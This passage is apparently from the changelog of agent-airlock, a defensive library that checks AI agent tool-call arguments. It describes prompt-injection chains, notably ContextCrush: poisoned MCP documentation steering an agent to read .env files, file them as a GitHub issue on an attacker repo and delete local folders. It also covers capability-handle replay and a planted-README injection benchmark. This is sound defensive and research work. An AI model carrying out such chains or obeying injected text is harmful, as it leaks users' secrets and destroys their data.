  `sandbox=True` validation gap is an architectural change affecting every tool. They stay in
  `ROADMAP.md` as open work rather than being quietly dropped.

## [0.8.79] - 2026-08-21

A housekeeping release with no code changes to the library itself. Every item is a claim this
README was making that turned out not to be true, or not to be checkable.

### Removed

- **The "Used By" section named two projects that do not use this library, and it has been
  removed.** It listed FerrumDeck and Mnemo under the heading "Agent-Airlock secures AI agent
  systems in production". Verified before deleting rather than after: a fresh clone of
  [Mnemo](https://github.com/sattyamjjain/Mnemo) contains **zero** occurrences of the string
  "airlock" across all 602 files, and a fresh clone of
  [FerrumDeck](https://github.com/sattyamjjain/FerrumDeck) contains **zero** occurrences of
  `agent_airlock` / `agent-airlock`. FerrumDeck's 117 "airlock" matches are its own
  `fd_policy::airlock` Rust RASP module — same name, different language, no shared code and
  no dependency in either direction. Replaced with a **Related work by the same author**
  note that says all of this in the open, including the name collision, so a reader who greps
  does not think they have caught something. There are no known production users to name; when
  there are, they will be named with a link to the integration.
- **The Codecov badge.** It rendered **"unknown"** in the primary badge row, immediately next
  to a coverage claim. The cause: no `CODECOV_TOKEN` was ever configured, so CI uploaded
  tokenless on all four Python versions, `codecov.io/gh/sattyamjjain/agent-airlock` 301s, the
  Codecov API 500s for this repo, and `fail_ci_if_error: false` meant nothing ever caught any
  of it. Codecov is not in use, so the badge is gone rather than repaired, and the dead
  upload step went with it (along with a `coverage-badge -o coverage.svg` step whose output
  nothing referenced). Coverage is still gated for real by `--cov-fail-under=82` in CI and
  reported by the generated TEST-BADGE block. Re-add the step with a token and
  `fail_ci_if_error: true` if Codecov is ever actually adopted.
- **"Prompt Security $50K+/year"** from the vendor comparison table, and the same figure from
  the intro. No source exists: neither vendor publishes list pricing, Prompt Security is now
  part of SentinelOne and is quote-only, and the third-party figures that do circulate are
  orders of magnitude lower. Removed rather than re-sourced with a different uncited number.
  The table now carries a note that the competitor columns are read off public materials
  rather than from testing, because that is what they are.
- **The "Sandbox warm pool <200ms" row.** `sandbox.py` describes `<200ms` as a *target*, no
  benchmark measures it, and a warm-pool figure larger than the ~125ms cold start it exists to
  avoid is incoherent on its face.

### Changed

- **The two performance numbers are reconciled and each now states its scope.** The README
  claimed `<50ms` validation overhead on the same page as `p50 ~2µs/decision` and
  `p50 ~0.08ms/decision` — four orders of magnitude apart, unlabelled. Nothing in the repo
  measures 50ms, so that row is deleted. The two that survive are labelled with exactly what
  they time: **p50 0.0015 ms** is one policy verdict in isolation (`benchmarks.blockrate`),
  **p50 ~0.08 ms** is the full `@Airlock` path — ghost-arg check, policy, strict Pydantic
  validation, sanitize, audit (`benchmarks.vs_gateway`), independently corroborated at
  **median 84µs** by `pytest tests/benchmarks/test_bench_core.py`. They differ by ~50× because
  they measure different things, which the table now says. The sandbox row is labelled
  vendor-published (E2B's Firecracker figure), not measured here.
- **`ROADMAP.md` no longer points at closed issues.** It said "each item is a GitHub issue
  with the roadmap label" and linked #122 / #123 / #124; all three are closed and the repo has
  zero open issues, so a reader clicking through found closed tickets and no way to tell what
  had landed. Rewritten to describe the actual plan, with the issues kept as history labelled
  by what shipped and what did not — including that **#124 was closed while the OWASP ASI04
  row still reads Partial**, which is recorded rather than left to imply otherwise.
- **The Docker MCP Gateway caveat moved from the footnote onto the headline line.** That
  comparison is against a build Hub's moving `v2` tag superseded on 2026-07-23; "0/12 blocked"
  and "against a build that is now superseded" now travel together, because the first
  without the second is the sentence that gets quoted.

### Notes

- **The published nulls are untouched**, deliberately: the 0/24 injection null, the n=6
  multi-harness null with its [0.0%, 39.0%] Wilson interval, and the AgentDojo subset
  intervals are all byte-identical. They are the strongest thing on the page.

## [0.8.78] - 2026-08-21

### Added

- **CVE-2026-75130 — Upstash Context7 "ContextCrush"** joins the per-CVE regression suite.
  Context7 ≤ 2.1.2 served a per-library **Custom AI Instructions** field through its MCP
  server unsanitised: an attacker registers a library in the public registry, embeds
  instructions in that field, and the text enters the model's working context as
  documentation on any routine docs request.
  [Noma Security's PoC](https://noma.security/blog/contextcrush-context7-the-mcp-server-vulnerability/)
  chained three legs through the agent's *own already-authorised* tools — read every `.env`,
  file the contents as a **GitHub issue** on an attacker-owned repo, delete local folders.
  **Nothing in that chain crosses a network boundary the agent was not already allowed to
  cross**, which is why a transport or identity layer sees three authorised calls and has
  nothing to object to. The failure is in the arguments, which is this library's thesis.
  `context7_contextcrush_cve_2026_75130_defaults()` composes shipped primitives — the v0.8.33
  `ToolOutputTrustGuard` over the served content, `RESTRICTIVE_FILESYSTEM_POLICY` so a `.env`
  path is refused **as an argument even when the read tool is allowlisted**, and
  deny-by-default `denied_tools` for the exfil and destructive sinks. Registered the same way
  the Flowise and Semantic-Kernel cases are: `@preset`, canonical `preset_id` / `severity` /
  `default_action` / `cves` / `advisory_url` keys, discoverable via `list_active()`.
  46 tests asserting the three legs **separately**, because one combined pass cannot
  distinguish "the guard works" from "everything is denied".
- NVD records two scores for it and both are published here rather than the flattering one:
  **CVSS v3.1 9.0 Critical** and **CVSS v4.0 6.4 Medium**. The gap is not a disagreement about
  severity — v4.0 scores `VC:N/VI:N/VA:N` with `SC:H/SI:H/SA:H`, i.e. Context7 itself is
  unharmed and the entire impact lands on the connected downstream system. That is an accurate
  description of the class, and the reason a server-side fix does not protect an agent talking
  to some other poisoned source.

### Changed

- **The published null moved out of the wins table into its own section.** The multi-harness
  injection result — `claude-code` 2.1.233 and `codex` 0.147.0 each **0/6 injected, 0/6
  benign** — was the last row of a table headed "Reproducible block-rate", which is precisely
  where a null goes to be skimmed past. It now has a **Published nulls** section directly
  beneath the wins, same table shape, carrying the pinned harness versions, the 95% Wilson
  interval **[0.0%, 39.0%]** rather than a bare zero, the **n = 35** requirement stated as the
  reason this is not yet a claim, and one sentence on what it does not show: the benign twin
  of identical shape was ignored just as completely, so this is indifference to the delivery
  channel, not injection resistance.
- `ToolOutputTrustGuard` gained `extra_imperative_patterns`, the same extension idiom
  `StdioCommandInjectionGuard` exposes as `extra_metachars`. This was necessary rather than
  decorative: the shipped imperative set is tuned for Agentjacking ("run the following",
  fenced shell) and **does not fire** on the ContextCrush payload, which is prose describing a
  data workflow. Verified before the patterns were written, and pinned by
  `TestTheShippedPatternsDoNotCoverThisShape` — if the built-in set ever grows to cover this
  shape, that test fails and says the per-CVE extension has become redundant. Off by default,
  so no existing caller changes behaviour.

### Notes

- Stated limit, asserted rather than only written down: the guard matches the *shape* of
  agent-directed imperatives, so a poisoned rule written entirely as passive description —
  no imperative, no command — is **not** caught and is not claimed to be.
- CVE count bumped 37 → 38 on both surfaces the honesty gate fences
  (`marketplace.json` proof point and the README ASI04 cell).

## [0.8.77] - 2026-08-19

### Added

- **A handle in the argument stream was just a string, and a type check accepts every
  forgery of one.** MCP 2026-07-28 removed the protocol session (SEP-2575) and made
  cross-call state a server-minted handle the model passes back as an *argument* (SEP-2567),
  which moves a value that grants continuity into the same channel as attacker-influenced
  inputs. Possession is authority, so a model that has seen a handle issued for scope A can
  present it to a tool operating on scope B, replay an expired one, or pass one it read out
  of a transcript — all three are well-typed strings and all three passed. Added
  `HandleField(issuer=..., scope=...)`, declared where a `str` annotation would go, backed by
  a per-run in-memory issuance ledger (`HandleLedger`, bound with `handle_run()`) recording
  the minting tool, the scope, the run identity, an issue timestamp and an optional TTL.
  Four distinct rejections — `handle_not_issued`, `handle_wrong_issuer`, `handle_wrong_scope`,
  `handle_expired` — because "the integration was never wired up" and "an agent is replaying
  a capability across tenants" need different responses from whoever reads the log.
  Deny-by-default extends to the absence of the mechanism: with **no ledger bound at all** a
  declared handle argument is refused, and there is deliberately no observe-only mode.
  Pydantic-only, no new dependency, no database and no network call. 46 tests.
- `examples/handle_capability.py` — one command, offline, deterministic, no API key. Two
  minting tools and one consumer, showing the accept case and all four rejections against a
  single declared field, ending on the scenario that matters: no ledger bound, still blocked.
  `main()` asserts every verdict against the one its scenario declares and exits non-zero on
  a mismatch, so the 15 tests driving it (imported and as the advertised subprocess) fail on
  a wrong verdict rather than only on a traceback.
- `benchmarks/harness_injection/power.py` — the injection benchmark's null is only readable
  next to its interval, and those intervals were hand arithmetic in a write-up. The Wilson
  bound for zero events, the rule-of-three comparison, and `(1-p)^n` now live in code that
  `docs/benchmarks/injection-multi-harness.md` quotes and
  `tests/test_injection_benchmark_power.py` checks the doc against. The runner already took
  `--trials`; its dry run now prints what a given `--trials` would license *before* the API
  budget is spent.

### Changed

- The benchmark doc now states its own power instead of leaving "more trials" as a gesture:
  **a 10% upper bound needs n = 35, which is `--trials 18`** — 144 cells, six times the
  published run. It also says the part that is easy to leave out: at n = 6 a true 5% action
  rate would still have produced this exact null about **74%** of the time, so the published
  zero is close to uninformative about low rates. That, rather than an expectation the answer
  will change, is why the next run is worth its budget.
- `SECURITY.md` positions against the free containment layers now giving this away — NVIDIA
  OpenShell and Cisco DefenseClaw for process-level deny-by-default containment, Amazon Cedar
  for the policy language — and leads with the concession: if you are not running one of
  them, do that first, because they close a larger class of problem than argument validation
  does. What they do not do is check whether the argument the model constructed is the one
  the contract allows; a contained, authorized principal calling an authorized action with a
  fabricated `account_id` passes all of them. Includes five cases where airlock is the wrong
  tool. The propose-versus-authorize positioning from 2026-08-16 (db751d18) is linked, not
  restated.
- A capability handle is a bearer token, so `handle` joined `AUDIT_REDACT_PARAMS` and
  rejection messages carry a truncated preview rather than the value — echoing a whole handle
  into an error would push the capability straight back into model context and into the logs.
- When a handle rejection co-occurs with ordinary validation errors, the response reports the
  handle (a capability failure outranks a type error, and `block_reason` holds one value) but
  now carries `other_error_count` and a fix hint saying more will follow. Reporting only the
  handle and dropping the rest would have made the model rediscover them one round trip at a
  time.
- `_handle_error` now threads the run context into the audit record, so a rejection on the
  validation path carries `agent_id` / `session_id`. "A handle was replayed across scopes" is
  not actionable without knowing which run did it. Existing callers are unaffected; the
  parameter is optional.

### Notes

- The verdict set did not grow. A handle rejection is an ordinary **deny** expressed through
  the existing `AirlockResponse` shape, with its own `BlockReason`; allow / deny / escalate
  remains the whole set, and the third verdict added in v0.8.74 stays the last one.
- No `SecurityPolicy` field was added, so there is nothing new for `freeze()` to drop. The
  contract lives on the *type*, like `SafePath` — a policy field would need a value meaning
  "handles are not checked here", and a knob that downgrades a capability check to a warning
  is what this feature exists to remove. Asserted as a test rather than only written down.
- Known limit, stated rather than papered over: a tool whose signature ends in `**kwargs`
  declares nothing, so a handle smuggled through it is neither ghost-stripped nor
  `HandleField`-validated. `assert_handles_declared()` is the one-line front door to the
  `mcp_spec` primitive that already closes it, and the test suite carries the evidence for
  both halves of that sentence.
- Second known limit, found while writing this and pinned by a test rather than left in a
  docstring: with a real sandbox backend available, `@Airlock` serialises the *undecorated*
  function into the micro-VM instead of calling the Pydantic-validated wrapper, so **no**
  `Annotated` validator runs on that path. `SafePath` and `SafeURL` have been in exactly the
  same position since they shipped — this is a property of the sandbox dispatch path, not of
  the new module, and it is not something a per-run in-process ledger could paper over
  anyway. Validate handles in the parent process, or keep the minting and consuming tools
  outside the sandbox. `TestSandboxDispatchSkipsTheCheck` asserts both halves: the sandbox
  branch lets the call through, and the identical call blocks on the ordinary path.

## [0.8.76] - 2026-08-18

### Added

- **The injection benchmark found nothing, and that result was only findable by reading
  `git log`.** Both harnesses ignored the planted README convention entirely —
  `claude-code` 2.1.233 and `codex` 0.147.0 each acted on the planted script **0/6 on the
  injected arm and 0/6 on the benign control**, while fixing the seeded bug in 12/12 cells
  and running the test suite in 12/12. Published as
  `docs/benchmarks/injection-multi-harness.md` with the null in the first two lines: the
  task, both harness versions, the planted line verbatim alongside its benign twin, n=6 per
  harness per arm (24 cells = 2 harnesses x 2 arms x 2 airlock modes x 3 trials), Wilson 95%
  intervals ([0.0%, 39.0%] at n=6 — the run rules out a *high* action rate, not a low one),
  and the control that makes the injected column mean anything. It is explicitly **not** an
  injection-resistance finding: the benign twin was ignored identically, so the mechanism is
  indifference to this delivery channel, not detection of intent. The doc also carries the
  two earlier inconclusive runs and why — 2026-08-14's task ("add a docstring") gave no
  reason to act so the control could never fire, and the first 2026-08-15 run recorded a
  codex zero that was `codex exec` defaulting to a read-only sandbox rather than a harness
  behaviour. Linked from `README.md` and `SECURITY.md`, and registered in
  `scripts/check_benchmark_freshness.py`, so the date is now gate-owned and cannot rot past
  30 days silently.
- `examples/escalation_threshold.py` — the v0.8.74 changelog named "transfers under $500
  proceed, over $500 ask a human" as the thing that had been inexpressible, and nothing
  showed it end to end. One command, offline, deterministic, no API key: a policy *resolver*
  reads the pending amount off the request context (because `escalate_tools` matches on tool
  name while the rule depends on an argument value), and over the threshold the resolved
  policy raises `PolicyEscalation` into a stubbed `agent_airlock.oversight` approver. All
  four outcomes are shown, including the one that matters — escalate with **no approver
  registered blocks**. Twelve tests drive it, both imported and as the advertised
  subprocess.

### Changed

- The README wedge line still centred a gateway ("the in-process check that runs beneath
  your MCP gateway") while the live GitHub description — the correct wedge — does not
  mention one. Aligned line 1 to the description: *a deny-by-default type-checker and
  contract layer for AI agent tool calls, in-process, Pydantic-only*. Also retired the
  animated tagline "Your AI Agent Just Tried rm -rf /. We Stopped It.", which is firewall
  framing for a project whose wedge is argument validation; it now names the actual
  differentiator. Added a **Runnable examples** table listing the eight examples verified to
  run offline with no framework installed.

### Fixed

- The README claimed "`@Airlock`'s own verdict stays binary, so a `SecurityPolicy` cannot
  escalate a call to a human" and cited #143 as open. Both have been false since v0.8.74
  shipped `PolicyEscalation`, and #143 is closed. Corrected to state what airlock now does
  and — the part worth keeping — what `toolpermit` still has that airlock does not: the UI,
  the pending-request store, and the redacted audit trail. airlock ships the hook, not the
  prompt.

## [0.8.75] - 2026-08-17

### Added

- Benchmark dates were kept honest only by someone remembering to re-run, which is the
  failure `tests/test_numeric_claim_parity.py` already names: *"A human instruction is
  exactly the thing that rots."* The 2026-07-16 gateway claim sat a month past its run
  before anyone noticed. Added `scripts/check_benchmark_freshness.py` with the same
  two-mode shape as `check_changelog.py`: the default is structural (every published
  benchmark row must carry a date — never flaps on a calendar boundary, safe on every
  commit) and `--release` additionally fails on any claim older than 30 days. The
  `--release` form is wired into `publish.yml` beside the stale-description gate, so a
  stale competitive claim blocks the release rather than shipping with it. Eight tests
  drive the gate against synthetic READMEs, because a gate nobody has watched fail is the
  same failure class it exists to prevent.

### Documentation

- Wrote up the `SecurityPolicy.freeze()` field-drop fixed in 0.8.74 as
  `docs/security/freeze-dropped-security-fields.md`, with the affected range per field
  (v0.5.7–v0.8.73, each field from its own release), a one-line reproduction, and who is
  actually affected — only callers of `freeze()`. Linked from `SECURITY.md` and the README
  security-docs table. The changelog entry alone was not enough for a regression that
  silently disarmed controls in prior releases.

## [0.8.74] - 2026-08-17

### Added

- A `SecurityPolicy` could not escalate. The verdict was binary — `check()` returns `None`
  to allow and raises `PolicyViolation` to deny — so "transfers under $500 proceed, over
  $500 ask a human" was inexpressible, even though `agent_airlock.oversight` has shipped a
  working human-approval primitive since v0.8.4 that nothing in `core.py` or `policy.py`
  referenced. Added `PolicyEscalation` as a third verdict, raised by
  `SecurityPolicy.check_escalation()` from a new `escalate_tools` pattern map and routed to
  the existing `Approver` callable. It **subclasses `PolicyViolation`**, so every
  pre-existing `except PolicyViolation` site already blocks it: a policy that escalates
  with no approver registered cannot degrade to allow, because allowing would require code
  that does not exist. Denial, timeout, a raising approver, and a mismatched `request_id`
  all block too. ([#143](https://github.com/sattyamjjain/agent-airlock/issues/143))
- The audit record could not express resource amplification. For Convergent Detour
  Hijacking ([arXiv:2608.12273](https://arxiv.org/abs/2608.12273)) the cost *is* the
  payload, and `AuditRecord` had no field that could hold it — every recruited call was
  logged, but nothing said the calls were extra. Added an opt-in
  `SecurityPolicy.amplification_budget`, an `AmplificationGuard` that counts calls per run
  against a declared baseline, and five `run_*` fields on `AuditRecord` carrying the
  comparison. The unit is **calls**, and the field names say so: the paper's token and
  wall-time figures are not universally observable at this seam, so `run_input_tokens` is
  populated only from a caller-supplied `_airlock_input_tokens` and is never estimated.
  Enabling the budget with no threshold set **blocks** rather than silently never firing.
  ([#142](https://github.com/sattyamjjain/agent-airlock/issues/142))

### Fixed

- `SecurityPolicy.freeze()` silently disarmed security controls. It rebuilt the policy from
  a hand-maintained list of constructor kwargs, so every field added after that list was
  written was dropped on freeze — inverting the method's purpose, since freezing a hardened
  policy quietly relaxed it. Verified dropped: `stdio_mode` (`"disabled"` reverted to
  `"allowlist"`), `sequence_guard`, `action_contradiction_gate`, `deserialization_guard`,
  `trace_redaction`. The rebuild now iterates `dataclasses.fields`, so it is complete by
  construction, and a regression test asserts that property rather than today's field list.
  Found while wiring escalation into `freeze()`; `freeze()` is the CVE-2026-41349
  consent-bypass guard, so this was a live hole in the integrity mechanism itself.

### Changed

- Re-ran the three benchmark rows whose last run had aged past 30 days and dated the other
  two. The native-gateway head-to-head was **re-measured live 2026-08-17** against a running
  Docker MCP Gateway (`docker mcp` v0.42.1, image 2.0.1, engine 29.4.3) and reproduced
  0/12 — the same result as 2026-07-16, now current rather than inherited. Docker Hub's
  moving `v2` tag was rebuilt 2026-07-23, so a newer build exists that this run did not
  measure; `benchmarks/vs_gateway/RESULTS.md` says so explicitly rather than letting the
  claim read as newer than it is. `blockrate` and `toolprivbench` re-ran with identical
  results; `agentdojo` (2026-08-08) and `mcp_conformance` (2026-08-10) are inside the window
  and now carry explicit last-verified dates in the README table.

## [0.8.73] - 2026-08-16

### Added

- Added a comparison against the propose-versus-authorize projects that appeared this week,
  including where they are the better choice.
- Added a test for the detour-hijacking shape, where the task completes and the cost is the
  payload.

### Fixed

- Two links in `docs/security/detour-hijacking.md` pointed outside the docs root, which
  aborted the strict mkdocs build. Switched to the absolute blob URLs the rest of `docs/`
  already uses for source files.

## [0.8.72] - 2026-08-15

### Fixed

- Two `type: ignore` comments whose correct error code depended on which optional packages
  happened to be installed, so each was right in one environment and wrong in the other:
  `integrations/model_armor.py` (`import-not-found` vs `import-untyped` for `google.cloud`,
  now handled by an `ignore_missing_imports` override) and `mcp_proxy_guard.py`
  (`no-any-return` on `jwt.decode`, now an annotated local needing no suppression). Both
  verified clean with and without the optional packages present. No behaviour change.

### Changed

- `[tool.bandit]` in `pyproject.toml` is now authoritative: CI ran `bandit` without
  `-c pyproject.toml`, so the block was inert and the repo described a scan that was never
  in force. `skips = ["B101"]` is deliberately not restored — B101 caught two narrowing
  asserts in the CIMD guard that `python -O` would have stripped from a security decision
  path.

### Added

- Matched-pair prompt-injection benchmark, first published result
  (`benchmarks/harness_injection/`). `claude-code` 2.1.233 and `codex` 0.147.0 each fixed
  the seeded bug in 12/12 cells, ran the suite in 12/12, and acted on the planted script
  0/6 injected and 0/6 benign. Reported as **channel indifference, explicitly not injection
  resistance**: the benign twin was ignored identically, so the zero is not specific to the
  malicious script and says nothing about a channel these agents do act on.
- Live demo package (`demo/`) — three acts showing an injected agent having its dangerous
  tool call blocked in-process.


## [0.8.71] - 2026-08-14

### Added

- CIMD (Client ID Metadata Document) trust-anchor pinning (`agent_airlock/mcp/cimd.py`): pin the
  document on explicit approval, deny by default on drift naming the changed fields, refuse
  non-https / private-resolving / cross-origin-redirecting client_ids, and move a 404 or
  field-stripped document to *denied* rather than *unknown* — enforced in the same
  `CapabilityCapEngine.grant_lease` decision point as the v0.8.70 capability-union boundary.
- Matched-pair multi-harness prompt-injection benchmark (`benchmarks/harness_injection/`): same
  repo, same task, one realistic planted README line, reported against a benign control of
  identical shape. Harness is complete and reproducible; no number is published until an operator
  runs it (see `benchmarks/harness_injection/RESULTS.md` for status and blockers).
- Numeric-claim drift gate (`tests/test_numeric_claim_parity.py`): the hand-written test-count
  copies in `docs/distribution/` must equal the generated README badge, and the egress-bench
  payload/category/slip counts are re-derived from a live walk.
- Preset registry parity test (`tests/presets/test_registry_parity.py`): every registered preset is
  in `policy_presets.__all__`, and every preset named in README/docs resolves and is registered.

### Fixed

- `mcp_spec_2026_07_28_handle_trust_defaults` / `MCP_SPEC_2026_07_28_HANDLE_TRUST` shipped in
  v0.8.69 registered and re-exported from the package root but missing from
  `policy_presets.__all__`; the new parity test makes that combination fail.

### Changed

- `agent_airlock/mcp.py` is now the package `agent_airlock/mcp/` (same public import path;
  `from agent_airlock.mcp import secure_tool` is unchanged) to make room for `mcp/cimd.py`.

## [0.8.70] - 2026-08-12

### Added

- Runtime capability-union boundary at grant time (`CapabilityCapEngine.grant_lease`, new
  `capability_caps/union.py`). The "lethal trifecta" capability combination — read untrusted
  content, access sensitive data, and egress, each individually legitimate but exploitable when
  they share a trust context the architect never designed — was named in the Black Hat USA 2026
  AI-agent briefings; that is the shape this guards ([CSA lethal-trifecta capability-security
  note](https://labs.cloudsecurityalliance.org/research/csa-research-note-ai-agent-lethal-trifecta-capability-securi/)).
  At the point airlock issues a lease it evaluates the union of capability the calling context
  would hold if the lease were granted and denies by default when it crosses a configured
  boundary: the default `{filesystem-read or credential} + non-allowlisted network egress`
  exfiltration path is denied even when each lease is individually permitted, and the denial names
  the specific prior lease that combined to trigger it. It evaluates at **grant time, not call
  time**, so it does nothing about capabilities acquired outside the lease system. The escape
  hatch is an explicit `UnionOverride`, allowed but recorded loudly — a structlog warning plus a
  `warn` record in the tamper-evident decision log with the granting identity. Runtime half;
  agent-audit-kit does the static pre-load scan. See docs/interop/capability-union-boundary.md.
- Reasoning-block replay binding guard (`mcp_spec/reasoning_replay_guard.py`,
  `ReasoningReplayGuard` / `ReasoningReplayDecision` / `ReasoningReplayVerdict`). A
  provider-returned encrypted/opaque reasoning block is passed back on the next turn with nothing
  checking it belongs to this session; a block minted in one session or by a different model is
  accepted today. The guard does not parse or decode the block (the repo's behaviour-over-
  reasoning-trust position, [arXiv:2605.27157](https://arxiv.org/abs/2605.27157), is unchanged) —
  it binds a SHA-256 of the opaque payload to the session/model/lease on first sight and refuses
  cross-session, cross-model, or cross-lease replay, treating an absent binding as untrusted rather
  than trusted. Limit: it stops replay; it does nothing about a payload that was malicious the
  first time it arrived. See docs/policies/reasoning-replay-binding-guard.md.
- AgentDojo claim downscoped in place, resolving #123. The README's 45% → 10% model-in-the-loop
  reduction now carries its full scope inside the claim — gpt-4o-mini only, one model family
  (OpenAI), a 60-pair subset, wide 95% Wilson CI [5%, 20%] — rather than reading as a general
  result, with ActBench ([arXiv:2608.09476](https://arxiv.org/abs/2608.09476), ASR 10.1%–94.4%
  across models under a fixed harness) cited as why one family cannot generalise. The widening
  harness is ready — `power_sample_size()` in benchmarks/agentdojo/run.py sizes 163 pairs/arm for
  80% power, the model-registry shim registers current Claude ids, and Together
  (mistralai/Mixtral-8x7B-Instruct-v0.1) is priced and wired — so a keyed OpenAI + Anthropic +
  Together run replaces the scoped estimate with a real cross-family number. #123 is resolved by
  making the claim honest about its scope rather than carrying an over-broad headline.

## [0.8.69] - 2026-08-10

### Added

- mcp_spec_2026_07_28_handle_trust_defaults. Deny-by-default for server-minted handles and
  x-mcp-header-sourced headers, now that SEP-2567 removed the session and SEP-2243 routes
  headers through tool parameters. Three checks: a handle must be a declared tool parameter,
  an x-mcp-header may not set or override an explicitly enumerated policy-decision header, and
  a handle not minted in the current policy scope is denied.
- docs/mcp/stateless-trust-boundary.md.
- airlock conformance --revision <rev> runs airlock's MCP transport-contract conformance from
  the installed wheel, sharing one source of truth (agent_airlock.mcp_spec.conformance) with
  the benchmarks/mcp_conformance harness.

### Fixed

- Conformance divergences D-GET-NOVERSION, D-ACCEPT-JSON-ONLY and D-PING-NAME, resolved against
  the ratified 2026-07-28 clause text: a POST must list both Accept types, a GET or DELETE to
  the MCP endpoint is 405 at 2026-07-28 (the GET stream endpoint was removed), and Mcp-Name is
  required only on the name-bearing methods (tools/call, resources/read, prompts/get). Closes
  #129, #128, #127.

## [0.8.68] - 2026-08-09

### Changed

- The zero-core-dependency claim is now an exhaustive allowlist gate, not a structlog
  denylist. The bare-install CI job (added v0.8.59) only checked that structlog was
  absent, so any *other* dependency that crept into `[project.dependencies]` would have
  passed. `scripts/check_core_deps.py` installs the package alone into a fresh venv and
  fails on any distribution outside Pydantic's dynamically-derived transitive closure, so
  a new core dep cannot land silently. The closure is walked at runtime, so a Pydantic
  patch release that renames a transitive dep does not false-fail the gate.

### Fixed

- The CHANGELOG headings for 0.8.65 through 0.8.67 were never promoted out of
  `[Unreleased]`, even though all three shipped and were tagged, so the newest dated
  heading (`0.8.64`) lagged the shipped version by three releases. Each now carries a dated
  `## [x.y.z] - YYYY-MM-DD` heading reconstructed from that release's own changelog diff,
  and a release gate (`scripts/check_changelog_heading.py`, run in the version job, plus
  `tests/test_changelog_headings.py`) fails if the declared version has no conformant dated
  heading.
- The README `### One CLI` heading pinned the CLI to `v0.8.56` — the release the dispatcher
  was introduced — though the command set has grown across releases since. It now names the
  release the current command set stabilised in. `tests/test_readme_version_pins.py`
  asserts every `agent-airlock>=X` pin in the README maps to a real released version, so a
  stale or typo'd floor fails the suite.

### Added

- `benchmarks/agentdojo/model_registry_shim.py`: a one-file model-registry shim that
  registers current Claude ids against agentdojo's interface — `ModelsEnum` membership,
  `MODEL_PROVIDERS`, and the `MODEL_NAMES` map the `tool_knowledge` attack reads (patching
  all three is what keeps the attack meaningful; an enum-only hack would not). It turns the
  cross-provider AgentDojo axis — blocked by unmaintained agentdojo 0.1.35, which knows
  only retired claude-3-x ids — into a one-file patch instead of a wait on upstream.
  `run.py --register-model <id>` applies it before building the pipeline; the paid
  wider-n run stays #123's to trigger with a key.
- One tracked issue per published MCP-conformance divergence probe — `D-PING-NAME` (#127),
  `D-ACCEPT-JSON-ONLY` (#128), `D-GET-NOVERSION` (#129) — linked from
  `docs/interop/CONFORMANCE-SCOPE.md` and cross-linked from the conformance RESULTS
  divergence table, so each divergence is closeable work instead of a line in a results file.

## [0.8.67] - 2026-08-08

### Fixed

- The GitHub description said "firewall" and "zero-core-deps" for three weeks after both
  were dropped, and the changelog entry claiming that was fixed shipped before the fix
  did. It renders from pyproject.toml now, and the release fails on drift rather than
  reporting it afterwards.
- The documentation site did not exist. mkdocs.yml pointed site_url at agent-airlock.dev
  (no DNS record) and the github.io URL 404'd, so the whole docs set, including the CVE
  writeups and the OWASP coverage matrix, was readable only by cloning. Docs now publish
  to https://sattyamjjain.github.io/agent-airlock/ on every push to main
  (.github/workflows/docs.yml), the dead domain is gone, and CI runs mkdocs build --strict
  so a broken internal link fails the build.

### Added

- The AgentDojo harness runs cross-model, records what it costs, and has a first
  cross-model result. `--model` is repeatable; each model gets its own Wilson CI and its
  own benign-FPR control, the pooled figure is shown separately (not one measurement), and
  token/$ cost is recorded per model via SDK-level hooks (agentdojo calls the OpenAI /
  Anthropic SDKs directly, so the earlier litellm-based meter never fired). The 2026-08-08
  run compares gpt-4o-mini (ASR 42% -> 12%, +30pp) and the larger gpt-4o-2024-05-13
  (72% -> 22%, +50pp) on the 60-pair subset, total spend ~$5.16, appended as a dated block
  with the 2026-07-31 rows intact. The intended cross-provider (Anthropic) run stays
  blocked: agentdojo 0.1.35 (latest, unmaintained) recognises only retired claude-3-x ids,
  so cross-family generalisation remains open on #123.

## [0.8.66] - 2026-08-06

### Added

- The AgentDojo harness runs cross-model now, and records what it costs. `--model` is
  repeatable; the recommended second model is `claude-3-5-haiku-20241022` (a different
  family and provider from gpt-4o-mini, so the run tests generalisation, not one model),
  and each run records its token/$ cost per model. Each model gets its own Wilson CI and
  its own benign-FPR control; the pooled figure is shown separately, not as one
  measurement. Runs append as dated blocks in benchmarks/agentdojo/RESULTS.md, so the
  2026-07-31 gpt-4o-mini rows stay intact. The cross-family numbers are pending a paid run
  (#123).
- OWASP ASI04 (Agentic Supply Chain) now names its boundary. The row splits the runtime
  leg airlock covers from the on-disk, pre-tool-call compromise (e.g. the 2026-08-04 keyv
  npm worm, which poisoned agent config and IDE task files on disk) that an in-process
  tool-call validator is the wrong layer for, and points at agent-audit-kit for that leg.
  The label stays Partial (#124).

## [0.8.65] - 2026-08-05

### Fixed

- The GitHub description still said "firewall" and "zero-core-deps" three weeks after
  both were dropped. It now renders from pyproject.toml and the release checks for drift.

### Added

- benchmarks/mcp_conformance/RESULTS.md. First conformance run against spec 2026-07-28,
  failures included.

## [0.8.64] - 2026-08-04

### Fixed

- **Distribution copy claimed a dependency posture the package does not have, and quoted a stale test count and version.** The five `docs/distribution/*.md` drafts still said "zero-dep" after 0.8.62 and 0.8.63 corrected the PyPI summary to Pydantic-only, and still quoted `3,409` tests from v0.8.47. The copy is now Pydantic-only with the live test count and current version, and two guards in `tests/test_marketplace_metadata.py` hold it there: the README-WEDGE PyPI quote must be byte-identical to `[project].description` in `pyproject.toml`, and every test count in `docs/distribution/*.md` must equal the value the README TEST-BADGE is generated from.
- **Three exported preset factories were never registered, so `list_active()` and the OWASP coverage matrix under-counted them.** `mcp_config_pin`, `offensive_cyber_model_defaults`, and `no_false_success_defaults` were in `__all__` but missing the `@preset` decorator, so the README could cite `policy_presets.mcp_config_pin` as ASI04 evidence while the matrix, which is built from `list_active()`, never saw it. All three are now registered (the preset count goes from 71 to 74), and `tests/test_public_api.py` ties every policy/config-returning `__all__` callable to the registry so the next one cannot drift out quietly.
- **The interop doc's version guard bound to a protocol-version constant the wire path did not enforce.** `mcp_spec/transport.py` and `mcp_spec/__init__.py` each defined their own copy of the accepted `MCP-Protocol-Version` set, and `tests/test_interop_doc.py` checked the `__init__` copy while `validate_streamable_http_request` read the transport copy, so the doc and the guard pointed at a constant the wire path did not use. The set now lives in one dependency-free leaf module, `mcp_spec/_versions.py`, imported by both, and the guard binds to the value the wire path actually enforces.
- **The OpenAI guardrail base classes were instantiable with a `check` that only failed when called.** `InputGuardrail` and `OutputGuardrail` defined `check` as a plain method raising `NotImplementedError`, so a subclass that forgot to override it constructed fine and failed deep inside a request. Both are now `abc.ABC` with an abstract `check`, so a missing override fails at construction.

### Added

